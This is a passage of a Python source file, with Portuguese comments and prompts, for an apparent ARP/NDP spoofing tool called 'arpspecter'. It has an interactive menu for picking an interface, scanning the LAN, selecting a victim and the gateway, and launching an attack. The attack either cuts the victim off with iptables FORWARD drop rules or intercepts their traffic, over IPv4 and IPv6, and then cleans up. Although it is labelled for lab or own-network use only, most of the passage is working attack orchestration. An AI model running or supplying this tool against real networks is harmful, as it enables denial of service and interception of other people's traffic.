            orig_v6_accept_redirects = fh.read().strip() or "1"
    except OSError:
        orig_v6_accept_redirects = "1"

    def _handler(_signum, _frame):
        sess.stopped.set()

    old_int  = signal.signal(signal.SIGINT,  _handler)
    old_term = signal.signal(signal.SIGTERM, _handler)

    sess.stopped.clear()
    sess.spoiled = False
    thread: Optional[threading.Thread] = None
    reactive: Optional[threading.Thread] = None

    try:
        if sess.uses_ipv4:
            write_forward(desired, False)
        if sess.uses_ipv6:
            write_forward(desired, True)
        log(f"ip_forward = {desired} (modo {sess.mode})", "ok")

        try:
            with open(PROC_IPV4_SEND_REDIRECTS, "w") as fh:
                fh.write("0")
        except OSError:
            pass
        try:
            with open(PROC_IPV6_ACCEPT_REDIRECTS, "w") as fh:
                fh.write("0")
        except OSError:
            pass

        install_drop_rules(sess)
        if sess.stopped.is_set():
            raise KeyboardInterrupt

        sess.spoiled = True
        thread = threading.Thread(
            target=poison_loop,
            args=(sess, iface),
            daemon=True,
            name="arpspecter-spoof",
        )
        thread.start()
        reactive = threading.Thread(
            target=reactive_loop,
            args=(sess, iface),
            daemon=True,
            name="arpspecter-reactive",
        )
        reactive.start()
        log("Spoofing ativo. Ctrl+C para interromper.", "warn")

        while not sess.stopped.is_set() and thread.is_alive():
            sess.stopped.wait(0.2)

    finally:
        try:
            sess.stopped.set()
            if thread is not None and thread.is_alive():
                thread.join(timeout=5)
                if thread.is_alive():
                    log("Thread de spoof não finalizou em 5s.", "warn")
            if reactive is not None and reactive.is_alive():
                reactive.join(timeout=5)
                if reactive.is_alive():
                    log("Thread reativa não finalizou em 5s.", "warn")
        except Exception as exc:
            log(f"Falha no join das threads: {exc}", "err")
        try:
            restore(sess, iface)
        except Exception as exc:
            log(f"Falha no restore ARP/NDP: {exc}", "err")
        try:
            remove_drop_rules(sess)
        except Exception as exc:
            log(f"Falha removendo regras FORWARD: {exc}", "err")
        try:
            if sess.uses_ipv4:
                write_forward(orig_forward_v4, False)
                log(f"ip_forward v4 restaurado ({orig_forward_v4}).", "ok")
            if sess.uses_ipv6:
                write_forward(orig_forward_v6, True)
                log(f"ip_forward v6 restaurado ({orig_forward_v6}).", "ok")
        except OSError as exc:
            log(f"Falha restaurando ip_forward: {exc}", "err")
        try:
            with open(PROC_IPV4_SEND_REDIRECTS, "w") as fh:
                fh.write(orig_v4_send_redirects)
            with open(PROC_IPV6_ACCEPT_REDIRECTS, "w") as fh:
                fh.write(orig_v6_accept_redirects)
        except OSError as exc:
            log(f"Falha restaurando redirects: {exc}", "err")
        finally:
            signal.signal(signal.SIGINT,  old_int)
            signal.signal(signal.SIGTERM, old_term)
            sess.stopped.clear()


# ---------------------------------------------------------------------------
# Comandos do menu
# ---------------------------------------------------------------------------

def cmd_detect_interfaces(sess: Session) -> None:
    print(f"\n{_C['cyan']}Detectando interfaces...{_C['nc']}")
    ifaces = detect_interfaces()
    if not ifaces:
        log("Nenhuma interface IPv4 encontrada.", "err")
        return

    print()
    print(f"{_C['bold']}{'#':>3}  {'Nome':<12}  {'Tipo':<13}  "
          f"{'IP':<16}  {'Subrede (CIDR)':<20}  MAC{_C['nc']}")
    print(hr())
    for i, i_f in enumerate(ifaces, 1):
        print(f"{i:>3}  {i_f.name:<12}  {i_f.kind:<13}  "
              f"{i_f.ip:<16}  {i_f.cidr:<20}  {i_f.mac}")
    print(hr())

    try:
        choice = input("\nEscolha a interface (0 = cancelar): ").strip()
    except (KeyboardInterrupt, EOFError):
        return
    if not choice.isdigit() or int(choice) == 0:
        return
    idx = int(choice) - 1
    if not 0 <= idx < len(ifaces):
        log("Índice inválido.", "err")
        return

    sess.interface = ifaces[idx]
    sess.hosts = []
    sess.target = None
    sess.gateway = None
    sess.gateway_linklocal = None
    sess.gateway_global = None
    sess.my_mac = sess.interface.mac
    sess.my_ipv6 = get_my_ipv6(sess.interface.name)
    log(f"Interface selecionada: {sess.interface.name} "
        f"({sess.interface.kind} — {sess.interface.cidr})", "ok")


def cmd_scan_network(sess: Session) -> None:
    if sess.interface is None:
        log("Selecione uma interface primeiro (opção 1).", "err")
        return
    try:
        hosts = scan_network(sess.interface)
    except RuntimeError as exc:
        log(str(exc), "err")
        return
    except OSError as exc:
        log(f"Erro de rede: {exc}", "err")
        return

    sess.hosts = hosts
    print()
    if not hosts:
        log("Nenhum host respondeu ao ARP sweep.", "warn")
        return
    log(f"{len(hosts)} host(s) descoberto(s).", "ok")
    print()
    print_hosts_table(hosts, sess.interface.ip, get_default_gateway_ipv4())


def cmd_attack(sess: Session) -> None:
    if sess.interface is None:
        log("Selecione uma interface primeiro (opção 1).", "err")
        return
    if sess.interface.kind not in ("Ethernet", "Wi-Fi"):
        log("Interface L2 obrigatória para ARP/NDP.", "err")
        return
    if not sess.hosts:
        log("Faça um escaneamento primeiro (opção 2).", "err")
        return

    gw_ipv4 = get_default_gateway_ipv4()
    print()
    print_hosts_table(sess.hosts, sess.interface.ip, gw_ipv4)

    try:
        idx_str = input("\nNúmero do alvo (0 = cancelar): ").strip()
    except (KeyboardInterrupt, EOFError):
        return
    if not idx_str.isdigit() or int(idx_str) == 0:
        return
    idx = int(idx_str) - 1
    if not 0 <= idx < len(sess.hosts):
        log("Índice inválido.", "err")
        return
    target = sess.hosts[idx]
    if target.ip == sess.interface.ip:
        log("O alvo não pode ser a própria máquina atacante.", "err")
        return

    try:
        mode = (input("Modo [cut/sniff] (default=cut): ").strip().lower()
                or "cut")
    except (KeyboardInterrupt, EOFError):
        return
    if mode not in ("cut", "sniff"):
        log("Modo inválido (use 'cut' ou 'sniff').", "err")
        return

    proto_default = "ambos" if sess.my_ipv6 else "4"
    try:
        proto = (input(
            f"Protocolo [4/6/ambos] (default={proto_default}): "
        ).strip().lower() or proto_default)
    except (KeyboardInterrupt, EOFError):
        return
    if proto in ("4", "ipv4"):
        protocol = "ipv4"
    elif proto in ("6", "ipv6"):
        protocol = "ipv6"
    elif proto in ("ambos", "a", "3", "both"):
        protocol = "both"
    else:
        log("Protocolo inválido (4, 6 ou ambos).", "err")
        return

    if protocol == "ipv6" and not sess.my_ipv6:
        log(f"Interface {sess.interface.name} sem link-local IPv6; "
            f"NDP não pode ser originado.", "err")
        return
    if protocol == "both" and not sess.my_ipv6:
        log(f"Interface {sess.interface.name} sem link-local IPv6; "
            f"modo 'ambos' requer IPv6.", "err")
        return

    gateway = next((h for h in sess.hosts if h.ip == gw_ipv4), None)
    if gateway is None:
        if not gw_ipv4:
            log("Não foi possível determinar o gateway IPv4.", "err")
            return
        log(f"Gateway {gw_ipv4} fora do scan; ARP...", "warn")
        gw_mac = resolve_mac_ipv4(gw_ipv4, sess.interface.name)
        if not gw_mac:
            log(f"Falha resolvendo MAC do gateway {gw_ipv4}.", "err")
            return
        gateway = Host(ip=gw_ipv4, mac=gw_mac, name="gateway", vendor="N/D")

    if protocol in ("ipv6", "both"):
        t6 = target.ipv6 or ""
        try:
            t6 = input(
                f"IPv6 do alvo [{t6 or 'fe80::...'}]: "
            ).strip() or t6
            ipaddress.IPv6Address(t6.split("%")[0])
        except (KeyboardInterrupt, EOFError):
            return
        except (ipaddress.AddressValueError, ValueError):
            log("IPv6 do alvo inválido.", "err")
            return
        target.ipv6 = t6

        gw6 = gateway.ipv6 or get_default_gateway_ipv6() or ""
        try:
            gw6 = input(
                f"IPv6 do gateway [{gw6 or 'fe80::1'}]: "
            ).strip() or gw6
            ipaddress.IPv6Address(gw6.split("%")[0])
        except (KeyboardInterrupt, EOFError):
            return
        except (ipaddress.AddressValueError, ValueError):
            log("IPv6 do gateway inválido.", "err")
            return
        gateway.ipv6 = gw6

    if protocol in ("ipv6", "both"):
        gw_ll = _discover_gateway_linklocal(
            sess.interface.name, gateway.mac,
        )
        if gw_ll:
            gateway_linklocal = gw_ll
        else:
            gateway_linklocal = gateway.ipv6
            log(f"Link-local do gateway não descoberto; envenenando só "
                f"{gateway.ipv6}.", "warn")

        gateway_global = gateway.ipv6_global
        try:
            neigh_out = subprocess.check_output(
                ["ip", "-6", "neigh", "show", "dev", sess.interface.name],
                stderr=subprocess.DEVNULL,
            ).decode()
        except (subprocess.CalledProcessError, FileNotFoundError):
            neigh_out = ""

        if not target.ipv6_global:
            for line in neigh_out.splitlines():
                parts = line.split()
                if "lladdr" not in parts:
                    continue
                mac = parts[parts.index("lladdr") + 1].lower()
                if mac != target.mac.lower():
                    continue
                addr = parts[0].split("%")[0]
                if addr.startswith("fe80:") or addr.startswith("ff"):
                    continue
                target.ipv6_global = addr
                break

        if not gateway_global:
            for line in neigh_out.splitlines():
                parts = line.split()
                if "lladdr" not in parts:
                    continue
                mac = parts[parts.index("lladdr") + 1].lower()
                if mac != gateway.mac.lower():
                    continue
                addr = parts[0].split("%")[0]
                if addr.startswith("fe80:") or addr.startswith("ff"):
                    continue
                gateway_global = addr
                break
    else:
        gateway_linklocal = None
        gateway_global = None

    print(f"\n  Alvo    : {target.ip}  ({target.mac})"
          + (f"  ipv6={target.ipv6}" if protocol in ("ipv6", "both") else ""))
    print(f"  Gateway : {gateway.ip} ({gateway.mac})"
          + (f"  ipv6={gateway.ipv6}" if protocol in ("ipv6", "both") else ""))
    print(f"  Modo    : {mode}    Protocolo: {protocol}")
    try:
        confirm = input("Confirmar ataque? [s/N]: ").strip().lower()
    except (KeyboardInterrupt, EOFError):
        return
    if confirm != "s":
        return

    sess.target = target
    sess.gateway = gateway
    sess.gateway_linklocal = gateway_linklocal
    sess.gateway_global = gateway_global
    sess.mode = mode
    sess.protocol = protocol
    sess.my_mac = sess.interface.mac

    run_attack(sess)


def cmd_status(sess: Session) -> None:
    print()
    print(f"{_C['cyan']}=== Status da Sessão ==={_C['nc']}")
    if sess.interface:
        i = sess.interface
        print(f"  Interface  : {i.name}  ({i.kind})")
        print(f"  IP/CIDR    : {i.ip}  ({i.cidr})")
        print(f"  MAC        : {i.mac}")
        print(f"  my_ipv6    : {sess.my_ipv6 or '—'}")
    else:
        print("  Interface  : (não selecionada)")

    print(f"  Hosts      : {len(sess.hosts)} descoberto(s)")

    if sess.target:
        print(f"  Alvo       : {sess.target.ip}  ({sess.target.mac})"
              + (f"  ipv6={sess.target.ipv6}" if sess.uses_ipv6 else ""))
    else:
        print("  Alvo       : (nenhum)")

    if sess.gateway:
        print(f"  Gateway    : {sess.gateway.ip}  ({sess.gateway.mac})")
        if sess.gateway_linklocal:
            print(f"  GW ll      : {sess.gateway_linklocal}")
    else:
        print(f"  Gateway    : {get_default_gateway_ipv4() or '(desconhecido)'}")

    print(f"  Modo       : {sess.mode}    Protocolo: {sess.protocol or '—'}")

    try:
        v4 = read_forward(False)
    except OSError:
        v4 = "?"
    try:
        v6 = read_forward(True)
    except OSError:
        v6 = "?"
    print(f"  ip_forward : v4={v4}  v6={v6}")

    print(f"  Firewall   : {'ATIVO' if sess.drop_active else 'inativo'}"
          f"   ({len(sess.drop_rules)} regra(s) rastreada(s))")
    for ipv6_flag, r in sess.drop_rules:
        proto = "v6" if ipv6_flag else "v4"
        print(f"    - [{proto}] {' '.join(r)}")
    print()


# ---------------------------------------------------------------------------
# Menu principal
# ---------------------------------------------------------------------------

def print_menu(sess: Session) -> None:
    print()
    print(f"{_C['cyan']}{hr('═')}{_C['nc']}")
    print(f"{_C['cyan']}║{_C['nc']}  {_C['bold']}ARPSPECTER v{__version__}{_C['nc']} — "
          f"ARP/NDP + iptables FORWARD (lab)")
    if sess.interface:
        alvo = sess.target.ip if sess.target else "—"
        proto = sess.protocol or "—"
        print(f"{_C['cyan']}║{_C['nc']}  iface: {sess.interface.name:<10} "
              f"alvo: {alvo:<16} hosts: {len(sess.hosts):<3} {proto}")
    else:
        print(f"{_C['cyan']}║{_C['nc']}  (nenhuma interface selecionada)")
    print(f"{_C['cyan']}{hr('═')}{_C['nc']}")
    print(f"  {_C['bold']}[1]{_C['nc']} Detectar Interfaces e Placas de Rede")
    print(f"  {_C['bold']}[2]{_C['nc']} Escanear a Rede Local")
    print(f"  {_C['bold']}[3]{_C['nc']} Selecionar Alvo e Iniciar Ataque")
    print(f"  {_C['bold']}[4]{_C['nc']} Ver Status da Sessão")
    print(f"  {_C['bold']}[5]{_C['nc']} Sair")
    print(f"{_C['cyan']}{hr('═')}{_C['nc']}")


def menu_loop(sess: Session) -> None:
    while True:
        print_menu(sess)
        try:
            choice = input(f"{_C['bold']}Escolha: {_C['nc']}").strip()
        except (KeyboardInterrupt, EOFError):
            print()
            return

        try:
            if choice == "5":
                return
            elif choice == "1":
                cmd_detect_interfaces(sess)
            elif choice == "2":
                cmd_scan_network(sess)
            elif choice == "3":
                cmd_attack(sess)
            elif choice == "4":
                cmd_status(sess)
            else:
                log("Opção inválida.", "warn")
        except KeyboardInterrupt:
            print()
            log("Interrompido. Voltando ao menu...", "warn")
        except Exception as exc:  # noqa: BLE001
            log(f"Falha inesperada: {exc}", "err")


# ---------------------------------------------------------------------------
# Entrypoint
# ---------------------------------------------------------------------------

def main(argv: Optional[list[str]] = None) -> int:
    parser = argparse.ArgumentParser(
        description="arpspecter — menu-driven ARP/NDP control (lab).",
        add_help=True,
    )
    parser.add_argument(
        "-V", "--version",
        action="version",
        version=(
            f"arpspecter {__version__}\n"
            f"Lab / rede própria apenas."
        ),
    )
    parser.add_argument(
        "--purge", action="store_true",
        help="Forçar purge de regras órfãs (ignora detecção de instância).",
    )
    args = parser.parse_args(argv)

    require_root()

    original_forward_v4: Optional[str] = None
    original_forward_v6: Optional[str] = None
    state_exists = False
    try:
        with open(STATE_FILE) as fh:
            lines = fh.read().splitlines()
        if len(lines) >= 2:
            original_forward_v4 = lines[0].strip()
            original_forward_v6 = lines[1].strip()
            state_exists = True
    except OSError:
        pass

    if not state_exists:
        original_forward_v4 = read_forward(False)
        original_forward_v6 = read_forward(True)
        try:
            with open(STATE_FILE, "w") as fh:
                fh.write(f"{original_forward_v4}\n{original_forward_v6}\n")
        except OSError:
            pass

    try:
        _purge_orphan_rules(force=args.purge)
    except Exception as exc:
        log(f"Purge abortado: {exc}", "warn")

    sess = Session()

    exit_ok = False
    try:
        menu_loop(sess)
        exit_ok = True
    except KeyboardInterrupt:
        print()
        exit_ok = True
    finally:
        sess.stopped.set()
        remove_drop_rules(sess)
        try:
            if read_forward(False) != original_forward_v4:
                write_forward(original_forward_v4, False)
                log(f"ip_forward IPv4 restaurado ({original_forward_v4}).",
                    "warn")
            if read_forward(True) != original_forward_v6:
                write_forward(original_forward_v6, True)
                log(f"ip_forward IPv6 restaurado ({original_forward_v6}).",
                    "warn")
        except OSError:
            pass
        if exit_ok:
            try:
                os.unlink(STATE_FILE)
            except OSError:
                pass

    print(f"{_C['green']}Até logo.{_C['nc']}")
    return 0


if __name__ == "__main__":
    sys.exit(main())